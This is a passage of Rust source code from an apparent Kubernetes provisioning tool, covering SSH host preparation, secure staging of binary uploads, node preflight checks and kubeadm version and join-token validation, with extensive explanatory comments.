        .chain(etcd_hosts.iter())
        .map(|h| {
            (
                h.hostname.as_deref().unwrap_or(h.ip.as_str()),
                h.ip.as_str(),
            )
        })
        .collect();
    if let Some(lb_ip) = control_plane_endpoint.as_deref() {
        provisioned.push((lb_label.as_str(), lb_ip));
    }
    check_distinct_node_addresses(&provisioned)?;

    let etcd_spec = if etcd_hosts.is_empty() {
        EtcdSpec::default()
    } else {
        EtcdSpec {
            mode: "external".to_string(),
            hosts: etcd_hosts,
        }
    };

    // `cluster kubeadm` (flags, no manifest) builds the SAME ClusterSpec that
    // an `apply -f` would build — hence it goes through the same `validate`/`apply_one`.
    let spec = ClusterSpec {
        mode: "ssh".to_string(), // the VMs were already created above; from here on it is SSH
        ssh,
        etcd: etcd_spec,
        control_plane_endpoint,
        control_plane: NodesSpec {
            replicas: None,
            hosts: control_plane,
        },
        workers: NodesSpec {
            replicas: None,
            hosts: worker_hosts,
        },
        k8s_version: args.k8s_version,
        pod_subnet: args.pod_subnet,
        service_subnet: args.service_subnet,
        cni: args.cni,
        network: args.net_block,
        kind: KindModeSpec::default(),
        vm: VmModeSpec::default(),
    };
    validate(&spec)?;
    apply_one(
        &args.name,
        &spec,
        args.copy_kubeconfig,
        args.cri_bin.as_deref(),
        match args.use_context {
            true => ContextTakeover::Switch,
            false => ContextTakeover::Keep,
        },
    )
}

fn create_and_wait(
    vm_name: &str,
    disk: &std::path::Path,
    args: &ProvisionArgs,
    ssh_public: &str,
    ssh: &SshSpec,
    timeout: Duration,
) -> Result<String> {
    // Cloud-init as INTENT and not as a seed ISO built here: this is the one
    // caller whose whole next step is `ssh delonix@<ip>`, so it is also the one
    // that broke hardest on a backend that cannot read a file from this host.
    // The engine turns this into a NoCloud ISO for the local backends and into
    // the node's own `--ciuser`/`--sshkeys` for Proxmox, which is what lets
    // `cluster kubeadm` provision onto a Proxmox node at all.
    let cfg = delonix_vm::VmConfig {
        name: vm_name.to_string(),
        disk: disk.to_string_lossy().into_owned(),
        vcpus: args.vcpus,
        memory: args.memory.clone(),
        network: args.network.clone(),
        // The subnet the operator DECLARED for this network, resolved here
        // because a provider may not read the registry (docs/discovery/61).
        // Without it the libvirt backend had nothing to define the network
        // WITH, so `--network` was accepted and then silently ignored — every
        // node landed on libvirt's `default` instead of the network asked for.
        network_subnet: super::network::subnet_of(&args.network),
        kernel: None,
        initrd: None,
        firmware: None,
        cmdline: None,
        seed: None,
        hostname: Some(vm_name.to_string()),
        ssh_keys: vec![ssh_public.to_string()],
        restart_policy: None,
        hugepages: false,
        cpu_affinity: None,
        devices: Vec::new(),
        backend: args.node_backend.map(str::to_string),
        net_mode: None,
        bridge: None,
        volumes: vec![],
        vnc: false,
        static_ip: None,
        ..Default::default()
    };
    delonix_vm::create(&state_root(), &cfg)?;
    wait_for_vm_ssh_ready(vm_name, ssh, timeout)
}

/// `label` no longer prints on the happy path — the calling `Progress` step
/// owns the visible line now (`apply_ssh`'s "Preparing N host(s) 🔧") — but
/// it still tags every error, so a failure is self-contained (which host,
/// which recipe) instead of relying on a scrolled-away "applying..." line.
/// What preparing a node needs. A struct and not eight positional arguments:
/// three of them are `&Path` to different binaries and two are the network
/// profile, so a call that swapped `cri_bin` and `cli_bin` — or `cri_service`
/// and the preflight — would compile and install the wrong file.
pub(crate) struct HostPrep<'a> {
    /// What the caller ASKED for — `None` when the manifest said nothing.
    /// Resolved to a concrete version inside `prepare_host`, never here, so
    /// there is one resolution and not one per field reader.
    pub k8s_version: Option<&'a str>,
    pub cri_bin: &'a std::path::Path,
    pub cri_service: &'a std::path::Path,
    pub cli_bin: &'a std::path::Path,
    /// `spec.cni` — which profile's prerequisites the preflight measures.
    pub profile: &'a str,
    /// The preflight to push when the node's golden predates it.
    pub preflight_script: Option<&'a std::path::Path>,
    /// `control-plane` or `worker` — which set of ports the preflight checks.
    ///
    /// The first thing in this struct that distinguishes the two roles:
    /// everything above is identical on every host and was written that way on
    /// purpose. The ports are not, because the sets differ (6443, 2379-2380,
    /// 10257 and 10259 exist only on a control plane), and asking a worker for
    /// a control plane's ports would refuse a node for a port nothing on it
    /// will ever bind.
    pub role: &'static str,
}

/// The two values [`HostPrep::role`] takes. Constants and not literals at the
/// call sites: the node preflight exits 2 on any other word, so a typo here
/// would be «uso incorrecto» on every host rather than a compile error.
pub(crate) const ROLE_CONTROL_PLANE: &str = "control-plane";
pub(crate) const ROLE_WORKER: &str = "worker";

fn prepare_host(target: &SshTarget, label: &str, prep: &HostPrep) -> Result<NodeIdentity> {
    // Same single resolution the image build uses: a manifest with no
    // `spec.k8sVersion` used to configure a `stable:/v1.31` apt repo on hosts
    // that `resolve_vm_image` had meanwhile defaulted to the 1.36 golden.
    let k8s_version = k8s_recipes::resolve_k8s_version(prep.k8s_version);
    for r in k8s_recipes::k8s_host_recipes(&k8s_version, &[]) {
        if remote::ssh_check(target, &r.check) {
            continue;
        }
        remote::ssh_run(target, &r.apply)
            .map_err(|e| Error::Invalid(format!("[{label}] {}: {e}", r.name)))?;
    }

    // AFTER the recipes, and on EVERY host rather than only on the one that
    // runs `kubeadm init`: a worker carrying the wrong kubeadm minor is as
    // broken as a control-plane, it just fails later and further away. The
    // recipes above have had their chance to install what was asked for; what
    // reaches here is what the node will really bootstrap with.
    check_requested_version_installed(
        label,
        prep.k8s_version,
        remote_kubeadm_version(target).as_deref(),
    )?;

    install_cri(target, label, prep.cri_bin, prep.cri_service)?;
    install_cli(target, label, prep.cli_bin)?;
    run_node_preflight(
        target,
        label,
        prep.profile,
        prep.role,
        prep.preflight_script,
    )?;
    // Read here rather than parsed out of the preflight's output, and the
    // reason is the one case that matters. `run_node_preflight` pushes the
    // script only when the node does not HAVE it — a golden that carries an
    // older copy keeps it — so the nodes whose identity is most likely to
    // collide, the ones cloned from an old image, are exactly the nodes whose
    // preflight would print no identity lines at all. The refusal cannot
    // depend on the version of a script that lives on the machine being
    // judged.
    Ok(read_node_identity(target))
}

/// Where the golden image installs the node preflight, and where
/// `prepare_host` looks for it. One constant, asserted by
/// `vmimage::the_preflight_lands_as_a_command` against the install step, so
/// the two cannot drift into "preflight not found" on every node.
pub(crate) const REMOTE_NODE_PREFLIGHT: &str = "/usr/local/bin/delonix-node-preflight";

/// Runs the node preflight for `profile`, AFTER the recipes have been applied
/// and the CRI is up — so it measures the node the bootstrap actually built,
/// not the one it inherited.
///
/// Why it is here and not only in the image: the image can persist a module
/// list and a sysctl file, but it cannot know whether the kernel of the
/// machine it was cloned onto has `vxlan`, whether systemd mounted bpffs, or
/// whether the CRI came up. Those are properties of a RUNNING node, and the
/// alternative to checking them is `kubeadm init` failing later with a message
/// about containerd, or — worse — a cluster that comes up and routes nothing
/// between nodes.
///
/// A host that does not carry the script yet (an older golden) gets it pushed:
/// a node prepared by this version is measured by this version, rather than
/// skipping the check because the image predates it. That is the same class of
/// fix as `install_cli`'s own (a golden bakes a binary from the day it was
/// built, and the bootstrap must not inherit it silently).
fn run_node_preflight(
    target: &SshTarget,
    label: &str,
    profile: &str,
    role: &str,
    script: Option<&std::path::Path>,
) -> Result<()> {
    if !remote::ssh_check(target, &format!("test -x {REMOTE_NODE_PREFLIGHT}")) {
        let Some(local) = script else {
            // Nothing to push and nothing installed: say so rather than
            // reporting a preflight that never ran as a pass.
            output::warn(&super::po::tf(
                "[{label}] node preflight skipped: {path} is not on the node and this run has no \
                 copy to push. The node was prepared; its network prerequisites were NOT verified",
                &[("label", label), ("path", REMOTE_NODE_PREFLIGHT)],
            ));
            return Ok(());
        };
        // Staged like every other upload (#846), not written to a fixed
        // `/tmp/delonix-node-preflight`: `apply_ssh` prepares nodes inside a
        // `thread::scope`, so a shared name races — two nodes staging at once
        // and one `mv` finding the file already moved — and a predictable
        // path in a world-writable directory is a symlink someone else can
        // plant first. `no_upload_targets_a_fixed_remote_tmp_path` is the
        // gate that caught this one.
        stage_and_install(target, local, "node-preflight", |staged| {
            format!("mv {staged} {REMOTE_NODE_PREFLIGHT} && chmod 0755 {REMOTE_NODE_PREFLIGHT}")
        })
        .map_err(|e| Error::Invalid(format!("[{label}] node preflight: {e}")))?;
    }
    // The role is a SECOND argument, and the script treats it as optional: a
    // node still carrying a preflight from an older release ignores it and
    // skips the port checks, rather than exiting 2 for «uso incorrecto» and
    // failing every host on an argument this release added.
    let out = remote::ssh_run(target, &format!("{REMOTE_NODE_PREFLIGHT} {profile} {role}"));
    match out {
        Ok(_) => Ok(()),
        // The script prints one line per check and exits non-zero naming what
        // is missing. Its output IS the diagnostic, so it is carried into the
        // error rather than replaced by "preflight failed".
        Err(e) => Err(Error::coded(
            6704,
            Error::Unavailable(super::po::tf(
                "[{label}] the node does not meet the prerequisites of the '{profile}' pod \
                 network:\n{detail}\nNothing was bootstrapped on this host. Each FAIL line names \
                 what is missing; a node built from a golden older than this release may simply \
                 need rebuilding (`delonix vm image build`)",
                &[
                    ("label", label),
                    ("profile", profile),
                    ("detail", &e.to_string()),
                ],
            )),
        )),
    }
}

/// What to pass to kubeadm's `--kubernetes-version`, or `None` to pass nothing.
///
/// **BUG FOUND LIVE** (`cluster kubeadm --k8s-version 1.34`, 2026-10-15, first
/// real two-node run of this path): the engine built the flag as
/// `--kubernetes-version=v{spec.k8sVersion}` verbatim, and `kubeadm` answered
///
/// ```text
/// error: version "v1.34" doesn't match patterns for neither semantic version
/// nor labels (stable, latest, ...)
/// ```
///
/// kubeadm requires a FULL semver there. `valid_version` accepts major.minor,
/// every shipped example uses it (`k8sVersion: "1.34"` in
/// `cluster-vm.yaml`, `cluster-ssh.yaml`, `cluster-kind.yaml`,
/// `full-kubernetescluster.yaml`), and the flag's own help says "minor
/// version" — so EVERY documented invocation of this path failed at
/// `kubeadm init`, after the VMs were created and the hosts prepared.
///
/// It is the exact MIRROR of the bug `k8s_repo_version` records: there a patch
/// version broke the apt repo URL, which only exists at minor level, and the
/// fix truncated for the repo path. Nobody checked the other direction, and
/// the two consumers of one field want opposite shapes.
///
/// **Why `None` and not `v{major}.{minor}.0`.** Appending `.0` would be worse
/// than the bug: measured on the golden this very run built, the installed
/// kubeadm is `1.34.12` and `preseed_k8s_images` cached `registry.k8s.io/...:
/// v1.34.12`. Asking for `v1.34.0` would make kubeadm request images that are
/// NOT in the node's store — turning a working offline node into one that
/// silently reaches for the network, or fails. Omitting the flag makes kubeadm
/// use its OWN version, which is by construction the one the golden installed
/// and the one that was pre-seeded.
///
/// A full semver is passed through untouched: an operator who pinned a patch
/// meant it, and `valid_version` already restricts the alphabet to digits and
/// dots so nothing here can reach a shell as anything else.
///
/// **Why the RAW spec field and not the resolved one.** The apt repo needs a
/// concrete version, so it goes through `resolve_k8s_version` — that is #848's
/// point and it stays. kubeadm is different: it must be pinned only when the
/// OPERATOR pinned it. Feeding it the engine's default would mean "the caller
/// did not choose" silently becomes "the engine chose for kubeadm", and the day
/// `DEFAULT_K8S_VERSION` carries a patch, that is a node asking for images it
/// does not have. So the two consumers deliberately read different things: the
/// repo path the resolved version, this one `spec.k8sVersion` as written.
pub(crate) fn kubeadm_version_arg(
    spec_version: Option<&str>,
    installed: Option<&str>,
) -> Option<String> {
    let v = spec_version?;
    // Three dot-separated numeric components = a full semver kubeadm accepts.
    // The operator pinned a patch; it travels through untouched.
    if v.split('.').count() >= 3 && v.split('.').all(|c| !c.is_empty()) {
        return Some(format!("v{v}"));
    }
    // Major.minor — the shape every shipped example uses, and the one kubeadm
    // refuses («"v1.34" doesn't match patterns for neither semantic version
    // nor labels»). This used to return `None` here, which is what made
    // `spec.k8sVersion` reach kubeadm as NOTHING: the cluster came up at
    // whatever version the golden image had, with no line saying so.
    //
    // The patch is taken from the NODE, never invented. That is the same
    // reasoning that refused to fake `.0`: on the golden this was first
    // measured, kubeadm is 1.34.12 and `preseed_k8s_images` cached v1.34.12
    // images, so `v1.34.0` would make kubeadm want images the node does not
    // have. `v1.34.12` is both a version kubeadm accepts and the one whose
    // images are already there.
    //
    // Only when the node's minor AGREES. A node that disagrees is refused by
    // `check_requested_version_installed` before this is ever read, and
    // falling back to `None` here keeps the old behaviour for the case where
    // the version could not be read at all — kubeadm then uses its own, which
    // is a defensible default, unlike a number this function made up.
    let installed = installed?;
    (k8s_recipes::major_minor(installed) == k8s_recipes::major_minor(v))
        .then(|| format!("v{installed}"))
}

/// The version of `kubeadm` actually installed on a node, without the leading
/// `v` (`"1.37.1"`). `None` when it could not be read — treated as "unknown"
/// by every caller, never as agreement.
fn remote_kubeadm_version(target: &SshTarget) -> Option<String> {
    let out = remote::ssh_run(target, "kubeadm version -o short 2>/dev/null").ok()?;
    let v = out.trim().trim_start_matches('v').to_string();
    // Must look like a version: the alternative is passing a stray line of
    // stderr into `--kubernetes-version=`.
    let ok = v.split('.').count() >= 2
        && v.split('.')
            .all(|c| !c.is_empty() && c.chars().all(|ch| ch.is_ascii_digit()));
    ok.then_some(v)
}

/// Does the kubeadm on this node satisfy what the manifest asked for?
///
/// **PURE**, so the rule is tested without a host. Compared at MINOR level:
/// the apt repo only exists at minor granularity, so a patch is whatever that
/// repo publishes today and pinning one is the operator's business, not a
/// mismatch.
///
/// This is the honest half of the `spec.k8sVersion` fix. The recipes now
/// install the requested minor; this refuses the cases they cannot fix — a
/// held package, a repo the node cannot reach, an air-gapped golden. Before
/// both, the request was dropped in silence and the only way to find out was
/// to read `kubectl version` on a cluster that was already built.
fn check_requested_version_installed(
    label: &str,
    requested: Option<&str>,
    installed: Option<&str>,
) -> Result<()> {
    let Some(req) = requested else {
        // Nothing was asked for: whatever the node has is the answer, which is
        // what `kubeadm_version_arg(None, _)` also says.
        return Ok(());
    };
    let Some(got) = installed else {
        return Err(Error::Invalid(super::po::tf(
            "[{label}] the manifest asks for Kubernetes {req} but `kubeadm version` could not be \
             read on this host, so there is no way to tell what it would bootstrap — fix the \
             node (is `kubeadm` installed and on PATH?) rather than letting the version be \
             whatever the image happened to carry",
            &[("label", label), ("req", req)],
        )));
    };
    if k8s_recipes::major_minor(got) == k8s_recipes::major_minor(req) {
        return Ok(());
    }
    Err(Error::Invalid(super::po::tf(
        "[{label}] the manifest asks for Kubernetes {req} and this host has kubeadm {got} — \
         refusing, because the cluster would be built at {got} with nothing saying so. The \
         packages are `apt-mark hold`-ed by design, so this is usually a golden image built for \
         another version: either rebuild it with `delonix vm image build --k8s-version {req}`, or \
         set `spec.k8sVersion: \"{gotmm}\"` to ask for what the image actually carries",
        &[
            ("label", label),
            ("req", req),
            ("got", got),
            ("gotmm", k8s_recipes::major_minor(got)),
        ],
    )))
}

/// Remote path the `delonix` CLI lives at (the golden image's own convention —
/// see `install.sh`).
const REMOTE_CLI_BIN: &str = "/usr/local/bin/delonix";

/// `(directory, file)` to stage ONE upload at: a directory of this operation's
/// own under `/tmp`, and `name` inside it.
///
/// BUG FIXED HERE, diagnosed live on 2026-10-15: `install_cli`/`install_cri`
/// used the FIXED paths `/tmp/delonix-cli`, `/tmp/delonix-cri` and
/// `/tmp/delonix-cri.service`, and `apply_ssh` prepares every host CONCURRENTLY
/// (`std::thread::scope`). Two prep operations that land on the same host — which
/// is what happens the moment two node records resolve to the same address —
/// therefore raced on one filename: one thread's `mv` consumed the file the
/// other had just `scp`ed, and the loser reported
///
/// ```text
/// error[DX-1000] invalid argument: [lab-cp1] delonix-cri: invalid argument:
/// [192.168.122.176] <ssh_run's command-failed prefix>: mv /tmp/delonix-cri ...
/// mv: cannot stat '/tmp/delonix-cri': No such file or directory
/// ```
///
/// — a message about a missing temp file, pointing nowhere near the duplicate
/// address that caused it. With a directory per operation the same situation is a
/// harmless repeat: each thread installs the identical binary over the same
/// destination.
///
/// The pid alone is NOT enough, and the counter is not decoration: the racing
/// threads are threads of ONE process, so they share it. Both parts are needed
/// — the pid for two concurrent `delonix` runs, the counter for two threads of
/// one run.
///
/// Shape (`<pid>.<seq>.<nanos>`) deliberately mirrors
/// `delonix_state::write_private_temp`, which names the LOCAL side of these same
/// transfers — one convention for "a temp path of our own", not two. The nanos
/// buy nothing against the race (the counter already settles that) and
/// everything against guessing it.
///
/// The file keeps its plain `name` INSIDE that directory: the uniqueness lives
/// in the directory, so `ls /tmp/delonix-stage.*/` on a node mid-prep still
/// shows an operator what is being installed.
fn remote_staging_path(name: &str) -> (String, String) {
    static NEXT: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);
    let seq = NEXT.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.subsec_nanos())
        .unwrap_or(0);
    let dir = format!("/tmp/delonix-stage.{}.{seq}.{nanos}", std::process::id());
    (format!("{dir}/{name}"), dir)
}

/// Uploads `local` into a staging directory this operation alone owns
/// ([`remote_staging_path`]) and runs the command `install` builds from the
/// staged path — the `mv` into place. Returns that command's output, for the one
/// caller that parses it (`kubeadm init`).
///
/// SECURITY, why a DIRECTORY and not just an unguessable filename: `scp` follows
/// symlinks and there is no remote `O_EXCL` to ask for. A local user on the node
/// who guesses the staged filename can pre-plant it as a symlink; `scp` then
/// writes through it, `mv` moves the SYMLINK into place, and systemd runs
/// content that user controls as root. A hard-to-guess name shrinks that window
/// but does not close it.
///
/// `mkdir` WITHOUT `-p` is the remote `O_EXCL`: it fails if the path already
/// exists at all, symlink included, so a squatted name is a loud error instead
/// of a hijack. `-m 700` then means nothing can be planted inside the directory
/// after we own it. This is the same defence
/// `delonix_state::write_private_temp` gets locally from `create_new`, whose own
/// hijacked-path test (in `delonix-state`'s `store.rs`) proves the primitive.
///
/// Created WITHOUT `sudo` on purpose ([`remote::ssh_run_as_user`]): the `scp`
/// that follows runs as the SSH user, so a root-owned `0700` directory would
/// refuse it. `/tmp` is writable by that user, and a directory they own is
/// exactly what is needed.
///
/// The removal rides along INSIDE the install command (`rc=$?` … `exit $rc`)
/// rather than taking a round-trip of its own: it then happens on the failure
/// path too, which matters because a unique name per operation means nothing
/// would ever overwrite the leftover.
///
/// The LOCAL file is the caller's to clean up (several build it with
/// `delonix_state::write_private_temp` and delete it right after); this function
/// only reads it.
fn stage_and_install(
    target: &SshTarget,
    local: &std::path::Path,
    name: &str,
    install: impl FnOnce(&str) -> String,
) -> Result<String> {
    stage_files_and_install(target, &[(local, name)], |dir| {
        install(&format!("{dir}/{name}"))
    })
}

/// [`stage_and_install`] for several files at once: each `(local, name)` is
/// uploaded as `<dir>/<name>` into ONE staging directory of this operation's
/// own, and `install` receives that directory. Same defence, same cleanup —
/// the directory goes with the install command, on the failure path too.
///
/// The etcd members, the etcd client PKI, the HAProxy config and the CNI
/// manifests used to go to fixed `/tmp/delonix-*` names, then `mv`'d into
/// place as root: a local user on the node could pre-plant any of them as a
/// symlink and have root install content they wrote — including the etcd
/// server key and the binary systemd runs (2026-12-02 production review).
pub(crate) fn stage_files_and_install(
    target: &SshTarget,
    files: &[(&std::path::Path, &str)],
    install: impl FnOnce(&str) -> String,
) -> Result<String> {
    let (_, dir) = remote_staging_path("");
    remote::ssh_run_as_user(target, &format!("mkdir -m 700 {dir}"))?;
    for (local, name) in files {
        if let Err(e) = remote::scp_to(target, local, &format!("{dir}/{name}")) {
            // The install command below is what normally removes the directory;
            // a failed upload never reaches it, and an empty directory per
            // attempt is still litter.
            let _ = remote::ssh_run_as_user(target, &format!("rm -rf {dir}"));
            return Err(e);
        }
    }
    remote::ssh_run(target, &staged_install_script(&install(&dir), &dir))
}

/// The remote script [`stage_and_install`] runs: the install command, then the
/// staging directory removed, then the install's OWN exit status.
///
/// `{ ...; }` groups `install_cmd` so that its own `&&` chain (and the trailing
/// `; true` one of them deliberately ends with) keeps the meaning it has when
/// read on its own. `rc=$?` has to be captured BEFORE the `rm`, or the status
/// this returns would be the cleanup's and every failed install would report
/// success.
fn staged_install_script(install_cmd: &str, dir: &str) -> String {
    format!("{{ {install_cmd}; }}; rc=$?; rm -rf {dir}; exit $rc")
}

/// Keeps the node's `delonix` CLI in step with `install_cri`'s own `delonix-cri` —
/// same idea, same sha256-check-then-replace shape, deliberately NOT merged
/// into one function: a CLI binary has no systemd unit to restart.
///
/// Why this exists at all: a golden image bakes in a `delonix` built on
/// whatever day the image was built, and `prepare_host` upgraded `delonix-cri`
/// (the gRPC server) from the day it was written — but every actual container
/// spawn goes through `delonix-cri`'s own `__apirun` re-exec, and THAT target
/// is the node's own `delonix`, found by name, not the freshly-installed CRI.
/// A node provisioned today from a two-month-old image was therefore running
/// brand-new CRI protocol handling on top of two-month-old container-spawn
/// logic — invisibly, because nothing checked, and no symptom points at a CLI
/// mismatch (the two binaries do not fail to talk to each other; the stale
/// one just quietly keeps whatever bugs it shipped with, user-switch-ordering
/// bugs included). Measured live on this exact golden image
/// (`delonix-vm-k8s:1.36`, baked-in CLI `0.66.0` from 2026-08-27): CoreDNS
/// crash-looped with the precise symptom a 2026-09-15 fix elsewhere in this
/// file documents as closed, because the fix never reached this node's CLI.
fn install_cli(target: &SshTarget, label: &str, cli_bin: &std::path::Path) -> Result<()> {
    let err = |e: Error| Error::Invalid(format!("[{label}] delonix CLI: {e}"));
    let local = vmimage::hex_sha256_file(cli_bin)?;
    let matches = remote::ssh_check(
        target,
        &format!("[ \"$(sha256sum {REMOTE_CLI_BIN} 2>/dev/null | cut -d' ' -f1)\" = \"{local}\" ]"),
    );
    if matches {
        return Ok(());
    }
    eprintln!(
        "{}",
        super::po::tf(
            "[{label}] the node's delonix CLI differs from this one's (sha256 {sha}) — \
             replacing it (delonix-cri re-execs it to spawn every container)",
            &[("label", label), ("sha", &local[..12])],
        )
    );
    stage_and_install(target, cli_bin, "delonix-cli", |staged| {
        format!("mv {staged} {REMOTE_CLI_BIN} && chmod +x {REMOTE_CLI_BIN}")
    })
    .map_err(err)?;
    Ok(())
}

/// Remote path the `delonix-cri` binary lives at.
const REMOTE_CRI_BIN: &str = "/usr/local/bin/delonix-cri";

/// What `install_cri` has to do on a host, decided from two facts.
#[derive(Debug, PartialEq, Eq)]
enum CriAction {
    /// The right binary is there and the service is up.
    Nothing,
    /// The right binary is there but the service is down: (re)install the unit
    /// and start it.
    Start,
    /// A different binary (or none) is there: replace it and restart.
    Replace,
}

/// Pure: the binary decides first. Asking only «is the service active?» is what
/// let the golden image's CRI win over any newer one — active, therefore skipped.
fn cri_action(binary_matches: bool, active: bool) -> CriAction {
    match (binary_matches, active) {
        (true, true) => CriAction::Nothing,
        (true, false) => CriAction::Start,
        (false, _) => CriAction::Replace,
    }
}

/// Makes the node run exactly the `delonix-cri` that was resolved — same
/// `sha256` — and SAYS which of the two it kept when they differed.
fn install_cri(
    target: &SshTarget,
    label: &str,
    cri_bin: &std::path::Path,
    cri_service: &std::path::Path,
) -> Result<()> {
    let err = |e: Error| Error::Invalid(format!("[{label}] delonix-cri: {e}"));
    let local = vmimage::hex_sha256_file(cri_bin)?;
    // `local` is a hex digest we just computed, so it is safe to interpolate.
    let matches = remote::ssh_check(
        target,
        &format!("[ \"$(sha256sum {REMOTE_CRI_BIN} 2>/dev/null | cut -d' ' -f1)\" = \"{local}\" ]"),
    );
    let active = remote::ssh_check(target, "systemctl is-active --quiet delonix-cri");
    match cri_action(matches, active) {
        CriAction::Nothing => {
            // The right binary is already running, possibly from an image that was
            // built before the default ceiling existed: give the node the ceiling
            // the cluster's system pods need, and restart only if it was missing.
            remote::ssh_run(target, &ensure_cri_ceiling_command()).map_err(err)?;
            return Ok(());
        }
        CriAction::Start => {}
        CriAction::Replace => {
            // A CRI already running is being replaced by a different one: the
            // operator has to hear it, not discover it from a byte count.
            eprintln!(
                "{}",
                super::po::tf(
                    "[{label}] delonix-cri differs from the resolved one (sha256 {sha}) — replacing it and restarting the service",
                    &[("label", label), ("sha", &local[..12])],
                )
            );
            stage_and_install(target, cri_bin, "delonix-cri", |staged| {
                format!("mv {staged} {REMOTE_CRI_BIN} && chmod +x {REMOTE_CRI_BIN}")
            })
            .map_err(err)?;
        }
    }
    // `restart`, not `enable --now`: on an active unit the latter does nothing,
    // and the old binary would keep running.
    stage_and_install(target, cri_service, "delonix-cri.service", |staged| {
        install_cri_unit_command(staged)
    })
    .map_err(err)?;
    Ok(())
}

/// Where the cluster's capability-ceiling drop-in lives on a node.
const REMOTE_CRI_CEILING_DROPIN: &str =
    "/etc/systemd/system/delonix-cri.service.d/10-cluster-ceiling.conf";

/// The remote command that installs the `delonix-cri` unit and (re)starts it,
/// moving it into place from `staged` — the path [`stage_and_install`] uploaded
/// it to, unique per operation so concurrent preps of the same host cannot
/// consume each other's upload.
///
/// A node this command bootstraps runs Kubernetes' own system pods — kube-proxy,
/// the CNI agent — which are `privileged` or ask for `NET_ADMIN` by design, and
/// the CRI's default capability ceiling refuses exactly that. So the cluster
/// bootstrap lifts the ceiling on ITS nodes, in a drop-in, as an explicit and
/// visible choice (the CRI warns about it at startup). The drop-in is written only
/// if absent: an operator who edits it, or who adds a later-sorted one of their
/// own to bound the node, keeps their setting on the next run.
fn install_cri_unit_command(staged: &str) -> String {
    format!(
        "mv {staged} /etc/systemd/system/delonix-cri.service && \
         {} && \
         systemctl daemon-reload && systemctl enable delonix-cri && systemctl restart delonix-cri",
        write_ceiling_dropin_if_absent(),
    )
}

/// The remote command for a node whose `delonix-cri` is already the right binary
/// and already running: write the ceiling drop-in if it is missing and, only then,
/// reload and restart (a CRI restart does not touch the containers it launched).
fn ensure_cri_ceiling_command() -> String {
    format!(
        "[ -e {REMOTE_CRI_CEILING_DROPIN} ] || {{ {} && systemctl daemon-reload && \
         systemctl restart delonix-cri; }}",
        write_ceiling_dropin_if_absent(),
    )
}

/// Shell fragment: create the drop-in directory and the drop-in, unless the
/// drop-in already exists.
fn write_ceiling_dropin_if_absent() -> String {
    let dropin = REMOTE_CRI_CEILING_DROPIN;
    let dir = dropin.rsplit_once('/').map_or("/", |(d, _)| d);
    format!(
        "mkdir -p {dir} && {{ [ -e {dropin} ] || \
         printf '[Service]\\nEnvironment=DELONIX_CRI_CAP_CEILING=all\\n' > {dropin}; }}"
    )
}

struct JoinInfo {
    token: String,
    ca_cert_hash: String,
    certificate_key: Option<String>,
}

/// kubeadm bootstrap token: `[a-z0-9]{6}.[a-z0-9]{16}`.
fn valid_kubeadm_token(s: &str) -> bool {
    let ok = |p: &str, n: usize| {
        p.len() == n
            && p.bytes()
                .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit())
    };
    s.split_once('.')
        .is_some_and(|(a, b)| ok(a, 6) && ok(b, 16))
}

/// `sha256:` followed by 64 hex digits.
fn valid_ca_cert_hash(s: &str) -> bool {
    s.strip_prefix("sha256:")
        .is_some_and(|h| h.len() == 64 && h.bytes().all(|b| b.is_ascii_hexdigit()))
}

/// Certificate key: 64 hex digits.
fn valid_certificate_key(s: &str) -> bool {
    s.len() == 64 && s.bytes().all(|b| b.is_ascii_hexdigit())
}

impl JoinInfo {
    /// These three values are scraped from the OUTPUT of `kubeadm` running on a
    /// remote control-plane and later interpolated into a `sudo -n bash -c`
    /// on every OTHER node. `shell_quote` only protects the ssh→bash boundary,
    /// never the content, so a compromised cp1 could smuggle `$(...)` in any of
    /// them (whitespace-splitting does not stop that). They have fixed formats:
    /// anything else is refused here, before it can reach a shell.
    fn check(self) -> Result<Self> {
        let bad = |what: &str| {
            Error::Invalid(format!(
                "kubeadm returned a {what} in an unexpected format — refusing to use it in a remote command"
            ))
        };
        if !valid_kubeadm_token(&self.token) {
            return Err(bad("join token"));
        }
        if !valid_ca_cert_hash(&self.ca_cert_hash) {
            return Err(bad("CA certificate hash"));
        }
        if let Some(k) = &self.certificate_key {
            if !valid_certificate_key(k) {
                return Err(bad("certificate key"));
            }
        }
        Ok(self)
    }
}

/// The file a previous `kubeadm init` leaves, and the check that says the
/// control plane it built is actually up.
const KUBEADM_INIT_MARKER: &str = "/etc/kubernetes/admin.conf";
/// `/readyz` and not `/healthz`: ready to SERVE is the property a join needs,
/// and the one `recover_join_info` is about to rely on when it asks the API
/// server for a token. The body is compared, not just the exit status: a
/// `kubectl` that cannot reach the API server also exits non-zero, and the
/// bounded `--request-timeout` is what keeps a dead API server from turning
/// one probe into a hang.
const KUBEADM_INIT_HEALTH: &str = "kubectl --kubeconfig=/etc/kubernetes/admin.conf \
                                   get --raw=/readyz --request-timeout=10s 2>/dev/null \
                                   | grep -qx ok";
/// The same pair for a previous `kubeadm join`.
const KUBEADM_JOIN_MARKER: &str = "/etc/kubernetes/kubelet.conf";
const KUBEADM_JOIN_HEALTH: &str = "systemctl is-active --quiet kubelet";

/// What a node that may have run kubeadm before is.
#[derive(Debug, PartialEq, Eq)]
enum PriorKubeadm {
    /// Never ran: go ahead.
    Fresh,
    /// Ran, and what it built answers: nothing to do.
    Healthy,
    /// Ran, and what it built does not answer: refuse, never build on it.
    Broken,
}

/// Decides [`PriorKubeadm`] from whether the marker file exists and a health
/// probe, retried a few times — an API server or a kubelet that just
/// restarted takes a moment. PURE over its two inputs.
///
/// Idempotency used to be decided by the file alone: an `init` that died after
/// writing `admin.conf` (an image pull timing out, `wait-control-plane`
/// expiring) made every later apply skip it and go on to joins against a
/// control plane that did not exist (2026-12-02 production review). It never
/// resets on its own: `kubeadm reset` deletes the node's etcd data, and that is
/// the operator's call.
fn classify_prior_kubeadm(
    marker_exists: bool,
    mut healthy: impl FnMut() -> bool,
    attempts: u32,
    pause: std::time::Duration,
) -> PriorKubeadm {
    if !marker_exists {
        return PriorKubeadm::Fresh;
    }
    for i in 0..attempts.max(1) {
        if healthy() {
            return PriorKubeadm::Healthy;
        }
        if i + 1 < attempts {
            std::thread::sleep(pause);
        }
    }
    PriorKubeadm::Broken
}

fn prior_kubeadm(target: &SshTarget, marker: &str, health: &str) -> PriorKubeadm {
    classify_prior_kubeadm(
